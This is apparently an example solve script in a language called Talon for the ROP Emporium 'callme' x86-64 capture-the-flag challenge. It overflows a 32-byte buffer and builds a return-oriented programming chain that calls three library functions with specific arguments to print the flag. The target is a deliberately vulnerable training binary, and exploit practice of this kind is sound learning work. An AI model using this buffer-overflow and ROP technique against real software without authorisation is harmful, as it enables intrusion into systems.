# callme (ROP Emporium, x86-64) solved in Talon.
#
# pwnme reads into a 32-byte buffer, so 40 bytes reach the saved return address.
# The flag appears only when callme_one, callme_two and callme_three all run, in
# that order, each with the arguments the library checks for:
#
#   rdi = 0xdeadbeefdeadbeef   rsi = 0xcafebabecafebabe   rdx = 0xd00df00dd00df00d
#
# Those are read from the library rather than assumed: an older release of this
# challenge wanted (1, 2, 3), and a chain built for that one prints "Incorrect
# parameters" here.
#
# callme loads libcallme.so from its own directory, so the process starts there.
#
# Run from the repository root on Linux:
#   talon run examples/ctf/callme/solve.talon

let elf = Elf("./examples/ctf/callme/callme")
let gadgets = ROP("./examples/ctf/callme/callme")

let align = gadgets.find_gadget("ret")
let pop_rdi = gadgets.find_gadget("pop rdi; ret")
let pop_rsi_r15 = gadgets.find_gadget("pop rsi; pop r15; ret")
let pop_rdx = gadgets.find_gadget("pop rdx; ret")

# The three values the library compares against, and the padding its rsi gadget
# consumes in r15.
let first = 0xdeadbeefdeadbeef
let second = 0xcafebabecafebabe
let third = 0xd00df00dd00df00d
let filler = 0

let args = p64(pop_rdi) + p64(first) + p64(pop_rsi_r15) + p64(second) + p64(filler) + p64(pop_rdx) + p64(third)

let payload = cyclic(40) + p64(align) + args + p64(elf.plt["callme_one"]) + args + p64(elf.plt["callme_two"]) + args + p64(elf.plt["callme_three"])

let p = process("./callme", cwd: "./examples/ctf/callme")
recvuntil(p, b"> ")
sendline(p, payload)
print(str(recvuntil(p, b"}")))
